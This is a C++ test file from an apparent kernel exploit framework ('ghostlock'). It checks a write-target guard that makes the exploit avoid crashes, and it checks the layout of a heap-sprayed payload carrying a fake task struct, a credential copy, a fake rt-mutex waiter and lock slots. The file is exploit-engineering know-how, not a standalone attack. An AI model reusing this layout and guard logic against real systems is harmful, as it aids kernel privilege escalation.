/* pass6 fixed-vector tests for the fail-closed write guard:
 *
 *  1. zero-page hard-reject (crash #11): empty_zero_page is the userspace
 *     zero-fill source page; any target overlapping it must be rejected BEFORE
 *     the image-span admit that hid the pass5 miss.
 *  2. eviction layout (crash #11 fix): the fake-lock slot area lives on the
 *     sprayed page and must not collide with any stamped payload region of
 *     either payload layout (select/compact and TCP fallback). */
#include "attack/write_guard.hpp"
#include "kernel/target_constants.hpp"

#include <cassert>
#include <cstddef>
#include <cstdint>
#include <cstring>
#include <iterator>
#include <vector>

using namespace ghostlock;

namespace {
    /* The sent payload is laid out at chunk offset + SKB_DATA_DELTA; the
     * stamped regions below are expressed as in-page offsets of
     * heap.current.base (= chunk base). */
    constexpr long long kPayloadDelta = -0xe80LL;

    constexpr std::uintptr_t page_off(std::size_t payload_off) {
        return static_cast<std::uintptr_t>(
                static_cast<long long>(payload_off) + kPayloadDelta);
    }

    struct Region {
        std::uintptr_t lo;
        std::uintptr_t hi; /* exclusive */
    };

    /* Stamped regions of the select/compact layout (from kernel/target.h
     * waiter/task constants and the payload builder). */
    constexpr Region kSelectStamps[] = {
        {page_off(target::payload::kLockOffset),
         page_off(target::payload::kLockOffset) + 0x20},           /* lock zeros */
        {page_off(target::payload::kFileOperationsOffset),
         page_off(target::payload::kFileOperationsOffset) + 0x100}, /* fops table */
        {page_off(target::payload::kCredentialCopyOffset),
         page_off(target::payload::kCredentialCopyOffset) + 0x100}, /* cred copy */
        {page_off(target::payload::kWaiterOffset),
         page_off(target::payload::kWaiterOffset) + 0x70},          /* waiter */
        {page_off(target::payload::kRightNodeOffset),
         page_off(target::payload::kRightNodeOffset) + 0x20},       /* right node */
        {page_off(target::payload::kLeftNodeOffset),
         page_off(target::payload::kLeftNodeOffset) + 0x20},        /* left node */
        /* fake_task: usage@0x40 .. pi_blocked_on@0x938 (+8) */
        {page_off(target::payload::kFakeTaskOffset),
         page_off(target::payload::kFakeTaskOffset) + 0x940},
    };

    /* Stamped regions of the TCP-fallback payload layout (delta 0). */
    constexpr Region kTcpStamps[] = {
        {target::payload::kLockOffset, target::payload::kLockOffset + 0x20},
        {target::payload::kWaiterOffset, target::payload::kWaiterOffset + 0x70},
        {target::payload::kTcpFakeTaskOffset,
         target::payload::kTcpFakeTaskOffset + 0x940},
        {target::payload::kTcpCredentialCopyOffset,
         target::payload::kTcpCredentialCopyOffset + 0x100},
    };

    bool overlaps(std::uintptr_t lo, std::uintptr_t hi, const Region &r) {
        return lo < r.hi && r.lo < hi;
    }
} // namespace

static void test_zero_page_hard_reject() {
    constexpr std::uintptr_t zp = 0xffffffc08298e000ULL; /* empty_zero_page alias */
    constexpr std::uintptr_t img_lo = 0xffffffc080000000ULL;
    constexpr std::uintptr_t img_hi = 0xffffffc090000000ULL;
    constexpr std::uintptr_t map_lo = 0xffffff8000000000ULL;
    constexpr std::uintptr_t map_hi = 0xffffff9000000000ULL;
    const attack::WriteTargetProof none{};

    /* Inside the zero page: always reject, class=zero-page, even when the
     * pass5 image span would have admitted it (the crash #11 miss). */
    for (std::uintptr_t off : {std::uintptr_t{0}, std::uintptr_t{0x40},
                               std::uintptr_t{0xff8}}) {
        const auto v = attack::classify_write_target(
                zp + off, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "zero-page") == 0);
        assert(!v.allowed);
        assert(std::strcmp(v.reason, "zero-page-shared") == 0);
    }

    /* Precedence: zero-page rejects even where sprayed / image / struct proof
     * would otherwise admit. */
    const attack::WriteTargetProof cover{zp, 0x1000};
    {
        const auto v = attack::classify_write_target(
                zp + 0x40, 8, img_lo, img_hi, zp, zp + 0x1000, map_lo, map_hi,
                zp, cover);
        assert(std::strcmp(v.klass, "zero-page") == 0 && !v.allowed);
    }

    /* Boundary: a span reaching into the page from below is rejected too. */
    {
        const auto v = attack::classify_write_target(
                zp - 8, 16, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "zero-page") == 0 && !v.allowed);
    }
    /* A span ending exactly at the page start is NOT zero-page. */
    {
        const auto v = attack::classify_write_target(
                zp - 8, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "zero-page") != 0);
    }
    /* A span starting exactly at the page end is NOT zero-page. */
    {
        const auto v = attack::classify_write_target(
                zp + 0x1000, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "zero-page") != 0);
    }
    /* zero_base == 0 (profile without empty_zero_page): the class is inactive
     * and the span admits as image exactly as in pass5. */
    {
        const auto v = attack::classify_write_target(
                zp, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, 0, none);
        assert(std::strcmp(v.klass, "image") == 0 && v.allowed);
    }

    /* Regression: the pass5 hierarchy below the new class is unchanged. */
    {
        const auto v = attack::classify_write_target(
                0x12340000, 8, img_lo, img_hi, 0x12340000, 0x12350000,
                map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "sprayed") == 0 && v.allowed);
    }
    {
        const auto v = attack::classify_write_target(
                img_lo + 0x10, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "image") == 0 && v.allowed);
    }
    {
        const auto v = attack::classify_write_target(
                0xffffff8012340000ULL, 8, img_lo, img_hi, 0, 0, map_lo, map_hi,
                zp, none);
        assert(std::strcmp(v.klass, "direct-map-alias") == 0 && !v.allowed);
    }
    {
        const auto v = attack::classify_write_target(
                0x400000, 8, img_lo, img_hi, 0, 0, map_lo, map_hi, zp, none);
        assert(std::strcmp(v.klass, "other") == 0 && !v.allowed);
    }
}

static void test_eviction_layout() {
    constexpr std::uintptr_t base = 0x12340000;
    /* The task's floor: the lock area starts at or above +0x500. */
    assert(attack::kSprayLockAreaBase >= 0x500);

    /* Budget-44 slot run (select_stack_route's fail-closed budget) stays on
     * the first payload chunk and inside the sprayed span. */
    constexpr std::uint32_t kBudget = 44;
    const std::uintptr_t area_lo = attack::spray_lock_slot(base, 0);
    const std::uintptr_t area_hi =
            attack::spray_lock_slot(base, kBudget - 1) + attack::kSprayLockSlotSpan;
    assert(area_lo == base + 0x2000);
    assert(area_lo == base + attack::kSprayLockAreaBase);
    assert(area_hi <= base + 0x8000);       /* first ORDER3 chunk */
    assert(area_hi <= base + 0x10000);      /* SKB_SEND_SIZE span */

    std::uintptr_t prev = 0;
    for (std::uint32_t i = 0; i < kBudget; i++) {
        const std::uintptr_t slot = attack::spray_lock_slot(base, i);
        const std::uintptr_t dirty_lo = slot;
        const std::uintptr_t dirty_hi = slot + attack::kSprayLockSlotSpan;
        /* Fresh slot per invocation: strictly advancing, no overlap with the
         * previous slot's dirty area. */
        assert(prev == 0 || dirty_lo >= prev + attack::kSprayLockSlotSpan);
        assert(slot >= base + 0x500);
        prev = slot;
        /* No collision with either layout's stamped regions. */
        for (const Region &r : kSelectStamps) {
            assert(!overlaps(dirty_lo, dirty_hi, r));
        }
        for (const Region &r : kTcpStamps) {
            assert(!overlaps(dirty_lo, dirty_hi, r));
        }
        /* Never the zero-fill source page region at the page base (crash #9
         * residue zone) and never the tree/value slots the erase relink
         * writes (base+0x100/+0x108). */
        assert(dirty_lo >= base + 0x110);
    }

    /* The rotation only wraps after kSprayLockSlotRotation uses; the budget
     * must stay under it so a route run never reuses a dirty slot. */
    assert(kBudget < attack::kSprayLockSlotRotation);
    /* Rotation wrap-around works as designed (slot 64 == slot 0). */
    assert(attack::spray_lock_slot(base, 64) == attack::spray_lock_slot(base, 0));
}

/* pass6.1: the payload image "readback" scan. Stamps of both payload layouts
 * are expressed as BUFFER offsets (= payload offsets: kLockOffset 0xe80 etc.,
 * see DIAGNOSIS6.md §2.1). */
namespace {
    constexpr Region kSelectBufferStamps[] = {
        {target::payload::kLockOffset, target::payload::kLockOffset + 0x20},
        {target::payload::kFileOperationsOffset,
         target::payload::kFileOperationsOffset + 0x100},
        {target::payload::kCredentialCopyOffset,
         target::payload::kCredentialCopyOffset + 0x100},
        {target::payload::kWaiterOffset, target::payload::kWaiterOffset + 0x70},
        {target::payload::kRightNodeOffset,
         target::payload::kRightNodeOffset + 0x20},
        {target::payload::kLeftNodeOffset,
         target::payload::kLeftNodeOffset + 0x20},
        {target::payload::kFakeTaskOffset,
         target::payload::kFakeTaskOffset + 0x940},
    };

    constexpr Region kTcpBufferStamps[] = {
        {target::payload::kLockOffset, target::payload::kLockOffset + 0x20},
        {target::payload::kWaiterOffset, target::payload::kWaiterOffset + 0x70},
        {target::payload::kTcpFakeTaskOffset,
         target::payload::kTcpFakeTaskOffset + 0x940},
        {target::payload::kTcpCredentialCopyOffset,
         target::payload::kTcpCredentialCopyOffset + 0x100},
    };

    constexpr std::size_t kPayloadBytes =
            static_cast<std::size_t>(attack::kPayloadChunkSize *
                                     attack::kPayloadChunks);

    void mark_stamps(unsigned char *buf, const Region *stamps, std::size_t n) {
        for (std::size_t c = 0; c < attack::kPayloadChunks; c++) {
            for (std::size_t r = 0; r < n; r++) {
                for (std::uintptr_t off = stamps[r].lo; off < stamps[r].hi; off++) {
                    buf[c * attack::kPayloadChunkSize + off] = 0xA5;
                }
            }
        }
    }
} // namespace

/* Zeroess invariant: with either layout's stamps materialized in the payload
 * image, every source window of the 44-slot run reads zero (and the union of
 * both layouts too). */
static void test_slot_zeroess_invariant() {
    for (int layout = 0; layout < 3; layout++) {
        std::vector<unsigned char> buf(kPayloadBytes, 0);
        if (layout == 0 || layout == 2) {
            mark_stamps(buf.data(), kSelectBufferStamps,
                        std::size(kSelectBufferStamps));
        }
        if (layout == 1 || layout == 2) {
            mark_stamps(buf.data(), kTcpBufferStamps,
                        std::size(kTcpBufferStamps));
        }
        for (std::uint32_t i = 0; i < 44; i++) {
            const std::uintptr_t slot_off =
                    attack::spray_lock_slot(0, i); /* page_base 0 -> offset */
            assert(attack::slot_window_first_nonzero(buf.data(), buf.size(),
                                                      slot_off) ==
                   attack::kSlotZeroOk);
        }
    }
}

/* Check logic: detection + off, rotation to the next fresh slot, bounded
 * abort, unmapped-window and empty-draw fail-closed paths. */
static void test_slot_zerocheck_logic() {
    constexpr std::uintptr_t base = 0x12340000;
    std::vector<unsigned char> buf(kPayloadBytes, 0);

    /* Clean payload: first drawn slot passes, exactly one attempt. */
    {
        std::uint32_t cursor = 0;
        std::size_t rejects = 0;
        const auto pick = attack::pick_lock_slot(
            base, [&]() { return attack::spray_lock_slot(base, cursor++); },
            [&](std::uintptr_t, std::size_t) { rejects++; },
            buf.data(), buf.size(), 4);
        assert(pick.ok);
        assert(pick.slot == attack::spray_lock_slot(base, 0));
        assert(pick.attempts == 1);
        assert(rejects == 0);
    }

    /* A planted nonzero byte at slot-relative k in slot 0's select-delta
     * window: reported off=k, and the next fresh slot (rotation) wins. */
    {
        const std::uintptr_t slot0_off = attack::spray_lock_slot(0, 0);
        const std::size_t planted_off = 0x11;
        buf[slot0_off + 0xe80 + planted_off] = 0x01;
        std::uint32_t cursor = 0;
        std::size_t rejects = 0;
        std::size_t reported_off = attack::kSlotZeroOk;
        const auto pick = attack::pick_lock_slot(
            base, [&]() { return attack::spray_lock_slot(base, cursor++); },
            [&](std::uintptr_t slot, std::size_t bad_off) {
                rejects++;
                reported_off = bad_off;
                assert(slot == attack::spray_lock_slot(base, 0));
            },
            buf.data(), buf.size(), 4);
        assert(pick.ok);
        assert(pick.slot == attack::spray_lock_slot(base, 1));
        assert(pick.attempts == 2);
        assert(rejects == 1);
        assert(reported_off == planted_off);
        assert(pick.bad_off == planted_off);
        buf[slot0_off + 0xe80 + planted_off] = 0;
    }

    /* All four slots dirty (one byte each, in a different window per slot):
     * bounded attempts, ok=false, every rejection reported. */
    {
        for (std::uint32_t i = 0; i < 4; i++) {
            const std::uintptr_t off = attack::spray_lock_slot(0, i);
            const std::size_t win = (i % 2) ? 0x00 : 0xe80; /* delta windows */
            buf[off + win + 3] = 0xff;
        }
        std::uint32_t cursor = 0;
        std::size_t rejects = 0;
        const auto pick = attack::pick_lock_slot(
            base, [&]() { return attack::spray_lock_slot(base, cursor++); },
            [&](std::uintptr_t, std::size_t) { rejects++; },
            buf.data(), buf.size(), 4);
        assert(!pick.ok);
        assert(pick.slot == 0);
        assert(pick.attempts == 4);
        assert(rejects == 4);
        assert(pick.bad_off == 3);
        for (std::uint32_t i = 0; i < 4; i++) {
            const std::uintptr_t off = attack::spray_lock_slot(0, i);
            buf[off + ((i % 2) ? 0x00 : 0xe80) + 3] = 0;
        }
    }

    /* A window outside the payload buffer fails closed (unmapped). */
    assert(attack::slot_window_first_nonzero(buf.data(), 0x100,
                                             attack::spray_lock_slot(0, 0)) ==
           attack::kSlotZeroUnknown);
    assert(attack::slot_window_first_nonzero(nullptr, kPayloadBytes, 0x2000) ==
           attack::kSlotZeroUnknown);

    /* A draw failure (slot 0) aborts without proceeding. */
    {
        std::size_t rejects = 0;
        const auto pick = attack::pick_lock_slot(
            base, []() -> std::uintptr_t { return 0; },
            [&](std::uintptr_t, std::size_t) { rejects++; },
            buf.data(), buf.size(), 4);
        assert(!pick.ok);
        assert(pick.attempts == 0);
        assert(pick.bad_off == attack::kSlotZeroUnknown);
        assert(rejects == 0);
    }

    /* Pure scan basics. */
    {
        const unsigned char clean[4] = {0, 0, 0, 0};
        assert(attack::slot_region_first_nonzero(clean, 4) == attack::kSlotZeroOk);
        const unsigned char dirty[4] = {0, 0, 7, 0};
        assert(attack::slot_region_first_nonzero(dirty, 4) == 2);
    }
}

int32_t main() {
    test_zero_page_hard_reject();
    test_eviction_layout();
    test_slot_zeroess_invariant();
    test_slot_zerocheck_logic();
    return 0;
}
